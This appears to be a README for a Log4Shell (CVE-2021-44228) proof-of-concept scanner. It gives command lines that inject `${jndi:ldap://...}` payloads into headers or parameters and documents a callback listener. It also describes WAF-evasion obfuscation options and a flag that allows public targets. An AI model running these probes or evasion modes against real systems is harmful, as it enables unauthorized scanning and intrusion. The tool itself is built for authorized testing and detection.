# t05 - log4shell (CVE-2021-44228) JNDI injection PoC

Python PoC that injects a `${jndi:ldap://...}` lookup into a target request and
runs a local callback listener on port 9090 to prove the lookup fired.

Files in this run: `log4shell.py` (the tool), `README.md` (this page), `demo/`
(the mock vulnerable server + sample output from the self-test).

## Quick start

```bash
cd /root/Desktop/offsec-skill/runs/t05

# 1) see what would be sent, send nothing, open no socket
python3 log4shell.py --url http://10.0.0.5/ --vector header --dry-run

# 2) header injection (listener auto-starts on 127.0.0.1:9090)
python3 log4shell.py --url http://10.0.0.5/api/echo \
    --vector header --header-name X-Api-Version --callback-host 192.168.56.1

# 3) parameter injection
python3 log4shell.py --url http://10.0.0.5/search --vector param --param q \
    --callback-host 192.168.56.1

# 4) listener only (e.g. you drive a real JNDI client yourself)
python3 log4shell.py --listen-only --bind 0.0.0.0 --listen-timeout 180
```

Exit codes: `0` callback seen / clean run · `2` usage · `3` no callback within
the wait window · `4` preflight failed · `5` target outside private/loopback
scope · `6` listener could not bind · `130` interrupted.

## How it works

1. Builds `payload = <prefix> + ${jndi:ldap://HOST:PORT/token} + <suffix>`
   (token is a random per-run marker; `--obfuscate lower|env|mixed` rewrites the
   `jndi` token for WAF demos, `--payload` sends a literal string).
2. Places it in a header (`--vector header`, `--header-name` repeatable) or a
   query / form parameter (`--vector param`, `--method GET|POST`). Values are
   percent-encoded by default (`--no-urlencode` to disable).
3. Preflights the target with a plain GET that carries no payload.
4. Starts the callback listener, sends the probe(s), then watches the port.

### Callback listener (one TCP port, two protocols)

The listener sniffs the first bytes on every connection and dispatches:

| First bytes | Detected as | Behaviour |
|---|---|---|
| `GET `/`POST `/... | HTTP (some JNDI/DNS gadget chains, or a shared-URL catch) | logs method, path, headers; replies `200 ok` |
| BER `0x30` | LDAP bind/search | decodes msgid + operation, extracts base DN / search strings, replies BindResponse `success` (0x61) or SearchResultDone (0x65) |
| anything else | raw TCP probe | logs remote + hex preview |

Every event is logged as
`[cb #N] TS PROTO from REMOTE summary`, with a `^ token match` line when the run
token appears in the bytes, and optionally appended to `--save-callbacks FILE`
(JSONL). The LDAP replies are empty success results - the tool never serves
bytecode, `.class` fetches are only flagged as `[REMOTE CLASS FETCH ATTEMPT]`.

## Options

| Flag | Meaning |
|---|---|
| `--url -u` | target URL (required unless `--listen-only`) |
| `--vector header\|param` | injection point (default `header`) |
| `--header-name NAME` | header(s) to hit, repeatable (default `User-Agent, X-Api-Version`) |
| `--param NAME` | parameter name (default `q`) |
| `--method GET\|POST` | param vector method |
| `--scheme ldap\|rmi\|dns\|http` | JNDI scheme in the payload (default `ldap`) |
| `--callback-host` / `--callback-port` | address the target should dial (default `127.0.0.1:9090`) |
| `--obfuscate` | `none` / `lower` / `env` / `mixed` |
| `--prefix` / `--suffix` | wrap the payload inside the header value |
| `--repeat N` | probes to send (default 1) |
| `--stop-after N` | hard cap on probes (default 10; `--repeat` cannot exceed it) |
| `--min-interval S` | spacing between probes (default 1.0 s) |
| `--timeout S` | HTTP/HTTPS timeout (default 8) |
| `--insecure` | skip TLS verification |
| `--dry-run` | print scope, payload, listener plan and the full raw request |
| `--no-listen` | probe without a listener (external listener handles callbacks) |
| `--listen-only` / `--listen-timeout` | listener-only mode; wait `<S>` seconds (default 20 / until Ctrl-C) |
| `--save-callbacks F` | append JSONL event log |
| `--no-preflight` / `--force` | skip or ignore the read-only reachability check |
| `--allow-public` | permit non-loopback/private targets (scope guard) |

Listener bind address defaults to `127.0.0.1` when `--callback-host` is
loopback, otherwise `0.0.0.0` (override with `--bind`).

## Self-test (demo/)

`demo/vulnerable_server.py` is a mock log4j web app: it logs the `X-Api-Version`
header and `q` parameter through a 2.14.1-like lookup emulator that resolves
`${jndi:...}` and callbacks the URL. `demo/selftest.sh` runs the whole loop:

```bash
cd demo && ./selftest.sh
```

Expected: dry-run prints the raw request and sends nothing; a real run against
the demo server shows `[cb ...] LDAP bind/search ...` on 9090 and exits 0 with
`verdict: VULNERABLE`. Sample transcript is in `demo/transcript.txt`.
